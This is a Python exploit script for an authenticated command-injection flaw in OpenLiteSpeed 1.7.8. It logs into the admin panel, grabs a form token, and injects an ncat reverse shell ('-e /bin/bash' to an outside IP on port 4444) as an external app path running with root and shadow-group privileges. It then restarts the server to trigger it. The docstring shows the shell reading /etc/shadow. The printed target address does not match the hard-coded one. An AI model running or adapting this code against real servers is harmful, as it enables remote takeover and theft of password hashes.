# Exploit Title: Openlitespeed WebServer 1.7.8 - Command Injection (Authenticated) (2)
# Date: 26/1/2021
# Exploit Author: Metin Yunus Kandemir
# Discovered by: cmOs - SunCSR
# Vendor Homepage: https://openlitespeed.org/
# Software Link: https://openlitespeed.org/kb/install-from-binary/
# Version: 1.7.8

import requests
import sys
import urllib3
from bs4 import BeautifulSoup

# Disable SSL warnings and certificate verification
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

"""
Description:
The "path" parameter has command injection vulnerability that leads to escalate privilege.
OpenLiteSpeed (1.7.8) web server runs with user(nobody):group(nogroup) privilege. However, extUser and
extGroup parameters could be used to join a group (GID) such as shadow, sudo, etc.
Details: https://github.com/litespeedtech/openlitespeed/issues/217
Example:
Step-1:
ubuntu@ubuntu:~$ cat /etc/shadow
cat: /etc/shadow: Permission denied
Step-2:
ubuntu@ubuntu:~$ nc -nvlp 4444
Listening on [0.0.0.0] (family 0, port 4444)
Step-3:
ubuntu@ubuntu:~/Desktop/exploits$ python3 openlitespeed.py 192.168.1.116:7080 admin MWE1ZmE2 shadow
[+] Authentication was successful!
[+] Version is detected: OpenLiteSpeed 1.7.8
[+] The target is vulnerable!
[+] tk value is obtained: 0.98296300 1612966522
[+] Sending reverse shell to 127.0.0.1:4444 ...
[+] Triggering command execution...
Step-4:
ubuntu@ubuntu:~$ nc -nvlp 4444
Listening on [0.0.0.0] (family 0, port 4444)
Connection from 127.0.0.1 54534 received!
cat /etc/shadow
root:!:18620:0:99999:7:::
daemon:*:17937:0:99999:7:::
bin:*:17937:0:99999:7:::
sys:*:17937:0:99999:7:::
sync:*:17937:0:99999:7:::
.
.
.
"""

def triggerCommandExec(target, s):
    data = {"act": "restart"}
    try:
        trigger = s.post(f"https://{target}/view/serviceMgr.php", data=data, allow_redirects=False, verify=False)
        if trigger.status_code == 200:
            print("[+] Triggering command execution...")
        else:
            print(f"[-] Something went wrong! Status code: {trigger.status_code}")
    except Exception as e:
        print(f"[-] Error triggering command execution: {e}")

def commandExec(tk, groupId, s, target):
    data = {
        "name": "lsphp",
        "address": "uds://tmp/lshttpd/lsphp.sock",
        "note": "",
        "maxConns": "10",
        "env": "PHP_LSAPI_CHILDREN=10",
        "initTimeout": "60",
        "retryTimeout": "0",
        "persistConn": "1",
        "pcKeepAliveTimeout": "",
        "respBuffer": "0",
        "autoStart": "2",
        "path": "/usr/bin/ncat -nv 192.168.45.199 4444 -e /bin/bash",
        "backlog": "100",
        "instances": "1",
        "extUser": "root",
        "extGroup": groupId,
        "umask": "",
        "runOnStartUp": "1",
        "extMaxIdleTime": "",
        "priority": "0",
        "memSoftLimit": "2047M",
        "memHardLimit": "2047M",
        "procSoftLimit": "1400",
        "procHardLimit": "",
        "a": "s",
        "m": "serv",
        "p": "ext",
        "t": "A_EXT_LSAPI",
        "r": "lsphp",
        "tk": tk
    }
    
    try:
        exec_req = s.post(f"https://{target}/view/confMgr.php", data=data, allow_redirects=False, verify=False)
        
        if exec_req.status_code == 200:
            if exec_req.text == "Illegal entry point!":
                print("[-] tk value is incorrect!")
                sys.exit(1)
            else:
                print("[+] Sending reverse shell to 127.0.0.1:4444 ...")
        else:
            print(f"[-] Something went wrong! Status code: {exec_req.status_code}")
            sys.exit(1)
            
        triggerCommandExec(target, s)
        
    except Exception as e:
        print(f"[-] Error during command execution: {e}")
        sys.exit(1)

def loginReq(target, username, password, groupId):
    # Create session with SSL verification disabled
    s = requests.Session()
    s.verify = False
    
    data = {"userid": username, "pass": password}
    
    try:
        login = s.post(f"https://{target}/login.php", data=data, allow_redirects=False, verify=False, timeout=30)
        
        if login.status_code == 302:
            print("[+] Authentication was successful!")
        elif login.status_code == 200:
            print("[-] Authentication was unsuccessful!")
            sys.exit(1)
        else:
            print(f"[-] Connection error! Status code: {login.status_code}")
            sys.exit(1)
            
        # Get version information
        try:
            version = s.get(f"https://{target}/index.php", timeout=30)
            versionSource = BeautifulSoup(version.text, "html.parser")
            v = versionSource.find('div', {'class': 'project-context hidden-xs'}).text
            version_num = v.split()[2]
            print(f"[+] Version is detected: OpenLiteSpeed {version_num}")
            
            if version_num == "1.7.8":
                print("[+] The target is vulnerable!")
            else:
                print(f"[-] Target version {version_num} may not be vulnerable")
                
        except Exception as e:
            print(f"[-] Error getting version information: {e}")
            sys.exit(1)
            
        # Getting tk value
        try:
            getTk = s.get(f"https://{target}/view/confMgr.php?m=serv&p=ext", timeout=30)
            source = BeautifulSoup(getTk.text, 'html.parser')
            tk_input = source.find('input', {'name': 'tk'})
            
            if tk_input:
                tk = tk_input.get('value')
                print(f"[+] tk value is obtained: {tk}")
                commandExec(tk, groupId, s, target)
            else:
                print("[-] Could not find tk value!")
                sys.exit(1)
                
        except Exception as e:
            print(f"[-] Error getting tk value: {e}")
            sys.exit(1)
            
    except requests.exceptions.SSLError as e:
        print(f"[-] SSL Error: {e}")
        print("[*] Trying to continue despite SSL error...")
    except Exception as e:
        print(f"[-] Connection error: {e}")
        sys.exit(1)

def main(args):
    if len(args) != 5:
        print("usage: %s targetIp:port username password groupId" % (args[0]))
        print("Example: python3 openlitespeed.py 192.168.1.116:7080 admin MWE1ZmE2 shadow")
        sys.exit(1)
    
    print("[*] Starting exploit...")
    print("[*] Note: SSL certificate verification is disabled")
    loginReq(target=args[1], username=args[2], password=args[3], groupId=args[4])

if __name__ == "__main__":
    main(args=sys.argv)
